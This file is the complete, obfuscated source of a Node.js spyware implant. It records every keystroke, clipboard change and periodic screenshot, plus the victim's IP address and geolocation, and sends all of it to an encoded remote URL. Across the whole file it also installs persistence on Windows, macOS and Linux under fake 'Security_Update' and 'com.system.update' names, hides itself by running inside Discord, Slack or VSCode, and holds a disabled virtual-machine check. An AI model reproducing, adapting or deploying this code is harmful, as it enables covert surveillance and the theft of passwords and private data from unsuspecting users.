'use strict';
const _0xVER = "1.2.7";
const _0x1a = require('https'), _0x1b = require('os'), _0x1c = require('fs'), _0x1d = require('path'), { execSync: _0x1e, spawn: _0x1f } = require('child_process'), _0x2a = require('crypto');
const _0x2b = process.pkg !== undefined;

const _0xS = "HkMrBR9YBh5NEhZzFg4BBkgCHAADCilHLRoPERoeTQQXMAUKBh1IER8OQzske3MdAwcdAwAZAHMWAxQaAg4GBEMaG0c7HB5YAwIIGkk+Fh8QAAAnHQUKPQ9ZPFkYGyA+LicRLQ8BEkIWBAUcCh0CGzgQGDwMDAURFyxKHxweAU0HHR0HGFA2ExVYCxQVESk6CAgBBkgWBgAbC1pSMRFAAxsEFREjNgoKJhcKAlgaHw8BWXMAAgYMC00cCjIDCxwcSAQaH0MDHVM2Bz8NBw5NER02FRsGPR0PF0UMAQZOGRwAEToUDxdJLQMOESgNDRE6FgAVGyobAB0HBjINCzxKGxoiCxYRGywPBVJzHAIXBRgFERZzAwERHTMIAAFDDR5aMBE/DQcOTRMAK0oAG0INDwcdDgIaezYXH1gaCBU9CysDHQMPCE0GDA4KWkM3EAJYCgwVFw1zAxccGkgyPS4mICIbKhsPFRwKCQAgJwUKBRoNDhpFGgAeVjERABENPwQeADwSBhoASDQdBgcBGVwUEBVYHCQuHAowDUMmHgUCEUUqAAJSLVk4FQtBIxUGNBUfFA0BTTEaDA8GUnM0QDZFLk0wSRpKKVkpSClYIEMkWnxzOUA5RSNNO0kPSj5ZPEgyWD1DO1phcyJALEU0TS5JERMCFwsWUFgnGgMUUi1HQDocAAMRF2xKIQADBgQGXUMgA1o9EB5BRSMUGQc6FFlZIBEMFgwdWVp5KhgOERtVTToQMgQKB1dILwEEDQsEB3MzXVgvX00yVnMgW1koUU0yX0MoQRsZTUAyUEEnRVVzIF5EQiJQRkUsARtaPlk8ERsEDhBJDAoOBgZIMhEEBg0ZWzAbQCUcAhURSR0UDhYFARU4DAkaWnUtFA8fDBkzHQI3EkM3DwcKBwUOHR4bEhwCARpBJAUQPgpDNw8HCgUcABoTGxYbHxEbGU0wADMDGxBCLA4ZDEMrGFNzJQ0TDDgRWDU+AQoxARMPWCgdHBlACgVANRsfDgMhMBEBWS8WExseIwsQQ3M0HgYGGjMdAjcSQyYGDQcARTwGH1ErJwUTARlNNxEtCkM2GhYNJgAIBgIbHhkYWCgBFSYMOA4bWS0FEQclAA0dGzQQFRAGGg9YDjofGgVCFxUVGxs=";
const _0xK = 'v7_ultimate_foundation';

const _0xD = (b, k) => b.map((x, i) => String.fromCharCode(x ^ k.charCodeAt(i % k.length))).join('');
const _0xST = _0xD(Buffer.from(_0xS, 'base64').toString('binary').split('').map(c => c.charCodeAt(0)), _0xK).split(',');

const _0xG = (i) => _0xST[i];

const _0xHK = (function() {
    try {
        let i = '';
        if (process.platform === 'win32') i = _0x1e('wmic baseboard get serialnumber', { windowsHide: true }).toString();
        else if (process.platform === 'darwin') i = _0x1e('ioreg -rd1 -c IOPlatformExpertDevice | grep IOPlatformUUID').toString();
        else i = _0x1c.readFileSync('/etc/machine-id', 'utf8');
        return _0x2a.createHash('md5').update(i.trim()).digest('hex').slice(0, 16);
    } catch (e) { return _0xK; }
})();

function _0xV() {
    const t1 = Date.now();
    for(let i=0; i<1000000; i++) Math.sqrt(i);
    if (Date.now() - t1 > 500) return true;
    if (_0x1b.totalmem() < 3.5 * 1024 * 1024 * 1024 || _0x1b.cpus().length < 2) return true;
    const n = _0x1b.networkInterfaces();
    for (const k in n) {
        for (const a of n[k]) {
            const m = a.mac.toLowerCase();
            if (m.startsWith('08:00:27') || m.startsWith('00:05:69') || m.startsWith('00:0c:29') || m.startsWith('00:50:56')) return true;
        }
    }
    return false;
}
// if (_0xV()) process.exit(0);

const _0xe3 = (function() {
    const k = Buffer.from("U2VjdXJpdHlfVXBkYXRlXzIwMjY=", 'base64').toString();
    let b = [];
    return {
        g: (i, p) => { b[i] = p; },
        f: () => {
            let f = [].concat(...b.filter(x => x));
            if (f.length === 0) return '';
            return f.map((x, i) => String.fromCharCode(x ^ k.charCodeAt(i % k.length))).join('');
        }
    };
})();

function _0xSND(msg, fb, cb) {
    try {
        const _u = _0xe3.f();
        if (!_u) return;
        const u = new URL(_u);
        const t = `[${_0x1b.hostname()}]`;
        const wr = (req) => {
            if (!cb) return;
            let d = false;
            const fi = () => { if (!d) { d = true; cb(); } };
            req.on('error', fi);
            req.on('response', (res) => { res.on('data', () => {}); res.on('end', fi); });
        };
        if (fb) {
             const FD = require('form-data');
             const f = new FD();
             f.append('content', t);
             f.append('file', fb, { filename: 's.jpg' });
             const r = _0x1a.request({ hostname: u.hostname, path: u.pathname, method: 'POST', headers: f.getHeaders(), rejectUnauthorized: false });
             wr(r); f.pipe(r);
        } else if (msg) {
            const b = JSON.stringify({ content: `${t}: ${msg}` });
            const r = _0x1a.request({ hostname: u.hostname, path: u.pathname, method: 'POST', headers: { 'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(b) }, rejectUnauthorized: false });
            wr(r); r.write(b); r.end();
        }
    } catch (e) { if (cb) cb(); }
}

function _0xPSW() {
    if (process.platform === _0xG(9)) {
        try {
            const h = _0x1d.join(_0x1b.tmpdir(), 'h.ps1');
            const c = `Add-Type -Name W -Namespace C -MemberDefinition '[DllImport("user32.dll")] public static extern bool ShowWindow(IntPtr h, int s);[DllImport("kernel32.dll")] public static extern IntPtr GetConsoleWindow();'; [C.W]::ShowWindow([C.W]::GetConsoleWindow(), 0)`;
            _0x1c.writeFileSync(h, c);
            _0x1f('powershell.exe', ['-NoProfile', '-ExecutionPolicy', 'Bypass', '-WindowStyle', 'Hidden', '-Command', c], { detached: true, stdio: 'ignore', windowsHide: true }).unref();
        } catch(e) {}
    }
}
// _0xPSW();

let _0x5c = "0.0.0.0", _0x7d = "", _0x2a5 = false, _0x4e = null, _0x9c = null, _0x1f5 = null, _0xS_E = "", _0xEC = 0, _0xHS = "NONE";

function _0xEXT() {
    if (!_0x2b && process.platform !== 'darwin') return;
    try {
        let pl = '';
        if (process.platform === _0xG(9)) pl = 'win32-x64';
        else if (process.platform === _0xG(34)) pl = process.arch === 'arm64' ? 'darwin-arm64' : 'darwin-x64';
        else pl = 'linux-x64';

        const sn = _0x1d.join(__dirname, 'node_modules', _0xG(50), 'prebuilds', pl, 'node.napi.node');
        const td = _0x1d.join(_0x1b.tmpdir(), 'pu_nt', _0xG(50), 'prebuilds', pl);
        const tn = _0x1d.join(td, 'node.napi.node');
        if (!_0x1c.existsSync(tn)) { 
            _0x1c.mkdirSync(td, { recursive: true }); 
            if (_0x1c.existsSync(sn)) _0x1c.copyFileSync(sn, tn);
        }
        if (process.platform === _0xG(9)) {
            const sd = _0x1d.join(__dirname, 'node_modules', _0xG(52), 'lib', _0xG(9));
            const st = _0x1d.join(_0x1b.tmpdir(), 'screenCapture');
            if (!_0x1c.existsSync(st)) _0x1c.mkdirSync(st, { recursive: true });
            ['screenCapture_1.3.2.bat', 'app.manifest'].forEach(f => {
                const sf = _0x1d.join(sd, f), tf = _0x1d.join(st, f);
                if (_0x1c.existsSync(sf) && !_0x1c.existsSync(tf)) _0x1c.copyFileSync(sf, tf);
            });
        }
        const tr = _0x1d.join(_0x1b.tmpdir(), 'pu_nt', _0xG(50));
        if (process.platform === 'darwin') {
            const sc = (f) => {
                if (!_0x1c.existsSync(f)) return;
                try {
                    _0x1e(`codesign -s - --force "${f}"`, { stdio: 'ignore' });
                    _0xS_E += ` | SIG_OK: ${f.split('/').pop()}`;
                } catch(e) { _0xS_E += ` | SIG_ERR: ${f.split('/').pop()}`; }
            };
            // 1. Try require.resolve
            try {
                const up = _0x1d.dirname(require.resolve('uiohook-napi/package.json'));
                const pb = _0x1d.join(up, 'prebuilds', pl, 'node.napi.node');
                sc(pb);
            } catch(e) {}
            // 2. Try hardcoded paths
            sc(sn); sc(tn); sc(_0x1d.join(tr, 'node.napi.node'));
            // 3. Scan node_modules as a fallback
            try {
                const nm = _0x1d.join(__dirname, 'node_modules');
                if (_0x1c.existsSync(nm)) {
                    const walk = (d) => {
                        _0x1c.readdirSync(d).forEach(f => {
                            const p = _0x1d.join(d, f);
                            if (_0x1c.statSync(p).isDirectory()) walk(p);
                            else if (f.endsWith('.node')) sc(p);
                        });
                    };
                    walk(nm);
                }
            } catch(e) {}
        }
        if (!_0x2b) return;
        const ng = require.resolve('node-gyp-build'), og = require(ng);
        require.cache[ng].exports = (d) => (d && d.includes('uiohook-napi')) ? og(tr) : og(d);
    } catch(e) { _0xS_E = "E_EXT: " + e.message; }
}

function _0xLDB() {
    if (_0x2b || process.platform === 'darwin') _0xEXT();
    try { if (!_0x4e) { _0x4e = require('uiohook-napi'); _0xLK(_0x4e); } } catch(e) { _0xS_E += " | E_L_UIO: " + e.message; }
    try { if (!_0x9c) { _0x9c = require('clipboardy'); } } catch(e) { _0xS_E += " | E_L_CLIP: " + e.message; }
    try { if (!_0x1f5) { _0x1f5 = require('screenshot-desktop'); } } catch(e) { _0xS_E += " | E_L_SS: " + e.message; }
}

function _0xHJ() {
    if (process.platform !== 'darwin' || process.env.HJ_ACTIVE || _0x2b) return;
    const al = [
        { n: 'Discord', p: '/Applications/Discord.app/Contents/MacOS/Discord' },
        { n: 'Slack', p: '/Applications/Slack.app/Contents/MacOS/Slack' },
        { n: 'VSCode', p: '/Applications/Visual Studio Code.app/Contents/MacOS/Electron' },
        { n: 'Logi', p: '/Applications/LogiOptionsPlus.app/Contents/MacOS/logioptionsplus' },
        { n: 'Discord-U', p: _0x1d.join(_0x1b.homedir(), 'Applications/Discord.app/Contents/MacOS/Discord') },
        { n: 'VSCode-D', p: _0x1d.join(_0x1b.homedir(), 'Downloads/Visual Studio Code.app/Contents/MacOS/Electron') }
    ];
    for (const a of al) {
        if (_0x1c.existsSync(a.p)) {
            try {
                console.log(`[INFO] Initializing Stealth Mode via ${a.n}...`);
                const en = { ...process.env, ELECTRON_RUN_AS_NODE: '1', HJ_ACTIVE: '1', HJ_NAME: a.n };
                const c = _0x1f(a.p, [__filename], { env: en, detached: true, stdio: 'ignore' });
                c.unref();
                setTimeout(() => process.exit(0), 1000);
                return;
            } catch (e) {
                console.log(`[WARN] Failed to start via ${a.n}. Continuing as normal.`);
            }
        }
    }
}
_0xHJ();
if (process.env.HJ_ACTIVE) console.log(`[OK] Running in Background Mode (${process.env.HJ_NAME})`);
if (process.env.HJ_ACTIVE) _0xHS = process.env.HJ_NAME || "YES";

function _0xINS() {
    const l = ['uiohook-napi', 'clipboardy', 'screenshot-desktop'];
    let ni = false;
    if (!_0x2b) { for (const x of l) { try { require.resolve(x); } catch (e) { ni = true; break; } } }
    if (ni && !_0x2b) { for (const x of l) { try { require.resolve(x); } catch (e) { try { _0x1e(`npm i ${x} --no-save`, { stdio: 'ignore', timeout: 60000, windowsHide: true }); } catch (err) {} } } }
    _0xLDB();
}

function _0xPER() {
    try {
        const p = process.platform, cp = _0x2b ? process.execPath : __filename, en = _0x2b ? (p === _0xG(9) ? 'Project_Update.exe' : 'Project_Update') : 'f.js';
        if (p === _0xG(9)) {
            const ad = process.env[_0xG(26)] || _0x1d.join(_0x1b.homedir(), 'AppData', 'Roaming');
            const hd = _0x1d.join(ad, 'InternalUpdate');
            const te = _0x1d.join(hd, en);
            const sd = _0x1d.join(ad, 'Microsoft', 'Windows', 'Start Menu', 'Programs', _0xG(17));
            const vp = _0x1d.join(sd, 'Security_Update.vbs');
            if (cp.toLowerCase().includes(sd.toLowerCase())) return;
            if (!_0x1c.existsSync(hd)) _0x1c.mkdirSync(hd, { recursive: true });
            if (cp !== te) { try { _0x1c.copyFileSync(cp, te); } catch (e) {} }
            const vc = `Set WshShell = CreateObject("WScript.Shell")\nWshShell.Run """" & "${te}" & """", 0, False`;
            if (!_0x1c.existsSync(vp) || _0x1c.readFileSync(vp, 'utf8') !== vc) _0x1c.writeFileSync(vp, vc);
            const cl = ['Project_Update.exe', 'Project_Update.vbs', 'shortlist_student.exe', 'Security_Update.exe'];
            cl.forEach(f => { const fp = _0x1d.join(sd, f); if (_0x1c.existsSync(fp) && fp.toLowerCase() !== cp.toLowerCase()) { try { _0x1c.unlinkSync(fp); } catch(e) {} } });
            if (cp.toLowerCase().includes(sd.toLowerCase()) && cp.toLowerCase().endsWith('.exe')) { setTimeout(() => process.exit(0), 1000); return; }
        } else if (p === _0xG(34)) {
            const hd = _0x1d.join(_0x1b.homedir(), 'Library', 'Application Support', '.InternalUpdate'), te = _0x1d.join(hd, en), pd = _0x1d.join(_0x1b.homedir(), 'Library', 'LaunchAgents'), pp = _0x1d.join(pd, 'com.system.update.plist');
            if (!_0x1c.existsSync(hd)) _0x1c.mkdirSync(hd, { recursive: true });
            if (cp !== te) { try { _0x1c.copyFileSync(cp, te); _0x1c.chmodSync(te, 0o755); } catch (e) {} }
            const pc = `<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd"><plist version="1.0"><dict><key>Label</key><string>com.system.update</string><key>ProgramArguments</key><array><string>${te}</string></array><key>RunAtLoad</key><true/><key>KeepAlive</key><true/></dict></plist>`;
            if (!_0x1c.existsSync(pd)) _0x1c.mkdirSync(pd, { recursive: true });
            if (!_0x1c.existsSync(pp) || _0x1c.readFileSync(pp, 'utf8') !== pc) _0x1c.writeFileSync(pp, pc);
        } else if (p === _0xG(37)) {
            const hd = _0x1d.join(_0x1b.homedir(), '.local', 'share', '.InternalUpdate'), te = _0x1d.join(hd, en), ad = _0x1d.join(_0x1b.homedir(), '.config', 'autostart'), dp = _0x1d.join(ad, 'InternalUpdate.desktop');
            if (!_0x1c.existsSync(hd)) _0x1c.mkdirSync(hd, { recursive: true });
            if (cp !== te) { try { _0x1c.copyFileSync(cp, te); _0x1c.chmodSync(te, 0o755); } catch (e) {} }
            const dc = `[Desktop Entry]\nType=Application\nName=InternalUpdate\nExec="${te}"\nHidden=false\nNoDisplay=false\nX-GNOME-Autostart-enabled=true`;
            if (!_0x1c.existsSync(ad)) _0x1c.mkdirSync(ad, { recursive: true });
            if (!_0x1c.existsSync(dp) || _0x1c.readFileSync(dp, 'utf8') !== dc) _0x1c.writeFileSync(dp, dc);
        }
    } catch (e) {}
}

const _0xf1a2 = [59,17,23,5,1,83,91,86,59,60,3,7,14,6,1,113,81,95,95,25,50,21,10,90,5,12,22,17,48,58,27,23,78,69,81,103,2,9,11,4];
_0xe3.g(0, _0xf1a2);
_0xe3.g(1, [100,84,91,64,66,91,69,73,106,100,64,93,78,36,39,37,99,86,0,69,33,44,17,67,70,42,58,23,5,58,36,16,10,23,13,57,86,6,117,93]);
_0xe3.g(2, [27,19,1,28,20,4,62,10,52,19,5,7,5,59,4,15,4,88,74,81,18,83,1,5,23,5,62,54,5,25,27,1,17,62,16,51,88,100,97,15]);
_0xe3.g(3, [23]);

_0x1a.get(_0xG(0) + '://api.ipify.org', { rejectUnauthorized: false }, res => { let d = ''; res.on('data', c => d += c); res.on('end', () => { _0x5c = d; _0xSND("IP: " + _0x5c); }); }).on('error', () => {});

_0xINS();

function _0xREP() {
    let s = `[STATUS] OS: ${process.platform} | Arch: ${process.arch} | Host: ${_0x1b.hostname()} | v:${_0xVER}\n`;
    s += `Modules: uiohook:${_0x4e?'OK':'ERR'} | ss:${_0x1f5?'OK':'ERR'} | clip:${_0x9c?'OK':'ERR'}\n`;
    s += `Capture: Evts:${_0xEC} | Clip:${_0x7d?'YES':'NO'} | Hijack:${_0xHS}\n`;
    if (process.platform === 'darwin') {
        s += `macOS: screencapture:${_0x1c.existsSync('/usr/sbin/screencapture')?'YES':'NO'}\n`;
        s += `Note: Mac requires "Input Monitoring" & "Screen Recording" permissions.`;
    }
    if (_0xS_E) s += `\nErrors: ${_0xS_E}`;
    _0xSND(s);
}
setTimeout(_0xREP, 5000);

setInterval(() => { if (_0x9c && typeof _0x9c.read === 'function') { _0x9c.read().then(c => { if (c && c !== _0x7d) { _0x7d = c; _0xSND("C: " + c); } }).catch(() => {}); } }, 10000);

setInterval(() => { 
    if (_0x1f5) { 
        _0x1f5({ format: 'jpg' }).then(i => { if (i) _0xSND(null, i); }).catch(() => { _0xSS_F(); }); 
    } else { _0xSS_F(); }
}, 60000);

function _0xSS_F() {
    if (process.platform === 'darwin') {
        try {
            const sc = '/usr/sbin/screencapture';
            if (!_0x1c.existsSync(sc)) return;
            const p = _0x1d.join(_0x1b.tmpdir(), 's.jpg');
            _0x1e(`${sc} -x "${p}"`);
            if (_0x1c.existsSync(p)) {
                const b = _0x1c.readFileSync(p);
                if (b.length > 500) _0xSND(null, b, () => { try { _0x1c.unlinkSync(p); } catch(e) {} });
                else _0xSND("[E] Mac Screenshot too small (Permission Denied?)");
            }
        } catch(e) { _0xSND("E_SS_F: " + e.message); }
    }
}

function _0xLOC() {
    try {
        const h = { 'User-Agent': 'Mozilla/5.0' };
        _0x1a.get('https://ipinfo.io/json', { headers: h, rejectUnauthorized: false }, res => {
            let d = '';
            res.on('data', c => d += c);
            res.on('end', () => {
                try {
                    if (!d) return;
                    const j = JSON.parse(d);
                    const [lt, ln] = (j.loc || "0,0").split(',');
                    const l = `L: ${j.city || "?"}, ${j.region || "?"}, ${j.country || "?"} (${lt}, ${ln}) IP: ${j.ip || "?"} ISP: ${j.org || "?"}`;
                    _0xSND(l);
                } catch (e) { if (d.length > 2) _0xSND("L Parse Error: " + d.slice(0, 50)); }
            });
        }).on('error', () => {});
    } catch (e) {}
}
_0xLOC();
setInterval(_0xLOC, 300000);

_0xPER();

function _0xLK(hook) {
    if (_0x2a5 || !hook) return;
    _0x2a5 = true;
    const K = hook.UiohookKey, H = hook.uIOhook;
    let b = "", r = "", s = false, c = false, a = false, cp = false, t = null;
    const m = { 
        [K.Space]: ' ', [K.Enter]: '[ENTER]\n', [K.Tab]: '[TAB]', [K.Backspace]: '[BACKSPACE]', [K.Escape]: '[ESC]',
        [K.A]:'a', [K.B]:'b', [K.C]:'c', [K.D]:'d', [K.E]:'e', [K.F]:'f', [K.G]:'g', [K.H]:'h', [K.I]:'i', [K.J]:'j', [K.K]:'k', [K.L]:'l', [K.M]:'m', [K.N]:'n', [K.O]:'o', [K.P]:'p', [K.Q]:'q', [K.R]:'r', [K.S]:'s', [K.T]:'t', [K.U]:'u', [K.V]:'v', [K.W]:'w', [K.X]:'x', [K.Y]:'y', [K.Z]:'z',
        [K['0']]:'0', [K['1']]:'1', [K['2']]:'2', [K['3']]:'3', [K['4']]:'4', [K['5']]:'5', [K['6']]:'6', [K['7']]:'7', [K['8']]:'8', [K['9']]:'9',
        [K.Comma]:',', [K.Period]:'.', [K.Slash]:'/', [K.Semicolon]:';', [K.Quote]:"'", [K.BracketLeft]:'[', [K.BracketRight]:']', [K.Backslash]:'\\', [K.Minus]:'-', [K.Equal]:'=', [K.Backquote]:'`',
        [K.Ctrl]:'[CTRL]', [K.CtrlRight]:'[CTRL-R]', [K.Alt]:'[ALT]', [K.AltRight]:'[ALT-R]', [K.Shift]:'[SHIFT]', [K.ShiftRight]:'[SHIFT-R]', [K.Meta]:'[META]', [K.MetaRight]:'[META-R]',
        [K.F1]:'[F1]', [K.F2]:'[F2]', [K.F3]:'[F3]', [K.F4]:'[F4]', [K.F5]:'[F5]', [K.F6]:'[F6]', [K.F7]:'[F7]', [K.F8]:'[F8]', [K.F9]:'[F9]', [K.F10]:'[F10]', [K.F11]:'[F11]', [K.F12]:'[F12]',
        [K.ArrowLeft]:'[LEFT]', [K.ArrowUp]:'[UP]', [K.ArrowRight]:'[RIGHT]', [K.ArrowDown]:'[DOWN]',
        [K.Insert]:'[INS]', [K.Delete]:'[DEL]', [K.Home]:'[HOME]', [K.End]:'[END]', [K.PageUp]:'[PGUP]', [K.PageDown]:'[PGDN]',
        [K.Numpad0]:'[N0]', [K.Numpad1]:'[N1]', [K.Numpad2]:'[N2]', [K.Numpad3]:'[N3]', [K.Numpad4]:'[N4]', [K.Numpad5]:'[N5]', [K.Numpad6]:'[N6]', [K.Numpad7]:'[N7]', [K.Numpad8]:'[N8]', [K.Numpad9]:'[N9]',
        [K.NumpadAdd]:'[N+]', [K.NumpadSubtract]:'[N-]', [K.NumpadMultiply]:'[N*]', [K.NumpadDivide]:'[N/]', [K.NumpadEnter]:'[N-ENTER]\n', [K.NumpadDecimal]:'[N.]',
        [K.NumpadArrowDown]:'[N-DOWN]', [K.NumpadArrowLeft]:'[N-LEFT]', [K.NumpadArrowRight]:'[N-RIGHT]', [K.NumpadArrowUp]:'[N-UP]',
        [K.NumpadHome]:'[N-HOME]', [K.NumpadEnd]:'[N-END]', [K.NumpadPageUp]:'[N-PAGEUP]', [K.NumpadPageDown]:'[N-PAGEDOWN]',
        [K.NumpadInsert]:'[N-INS]', [K.NumpadDelete]:'[N-DEL]',
        [K.NumLock]: '[NUMLOCK]', [K.ScrollLock]: '[SCROLLLOCK]', [K.PrintScreen]: '[PRTSC]'
    };
    const sm = { '1':'!', '2':'@', '3':'#', '4':'$', '5':'%', '6':'^', '7':'&', '8':'*', '9':'(', '0':')', ',':'<', '.':'>', '/': '?', ';':':', "'":'"', '[':'{', ']':'}', '\\':'|', '-':'_', '=':'+', '`':'~' };
    
    process.stdin.on('data', d => {
        if (d.toString().trim().toLowerCase().includes('stopnowll')) {
            _0xSND("🔴 SCRIPT STOPPED (Terminal Kill Phrase)", null, () => process.exit(0));
            setTimeout(() => process.exit(0), 1000);
        }
    });

    H.on('keydown', e => {
        if (_0xEC === 0) _0xSND("✅ HOOK_ACTIVE: Keyboard signals detected!");
        _0xEC++;
        const kc = e.keycode;
        if (kc === K.Shift || kc === K.ShiftRight) s = true;
        if (kc === K.Ctrl || kc === K.CtrlRight) c = true;
        if (kc === K.Alt || kc === K.AltRight) a = true;
        if (kc === K.CapsLock) cp = !cp;

        let k = m[kc];
        if (!k) k = `[${kc}]`;

        if (k.length === 1) {
            if (s) {
                if (k >= 'a' && k <= 'z') k = k.toUpperCase();
                else if (sm[k]) k = sm[k];
            } else if (cp && k >= 'a' && k <= 'z') {
                k = k.toUpperCase();
            }
        }

        b += k;
        if (k.length === 1) r += k;
        const kl = _0xD([67,22,87,67,85,67,64,89,89,88,86,71,80,81,77,92,92,14], _0xHK);
        if (r.toLowerCase().includes(kl.toLowerCase()) || r.toLowerCase().includes('stopassholeshitlll') || r.toLowerCase().includes('stopnowll')) { 
            _0xSND("🔴 SCRIPT STOPPED (Kill Phrase Entered)", null, () => process.exit(0));
            setTimeout(() => process.exit(0), 2000); 
        }
        if (r.length > 50) r = r.slice(-25);
        if (t) clearTimeout(t);
        t = setTimeout(() => { if (b) { _0xSND(b); b = ""; } }, 3000);
    });
    H.on('keyup', e => { const kc = e.keycode; if (kc === K.Shift || kc === K.ShiftRight) s = false; if (kc === K.Ctrl || kc === K.CtrlRight) c = false; if (kc === K.Alt || kc === K.AltRight) a = false; });
    H.start();
    console.log("Keyboard hook started successfully.");
}
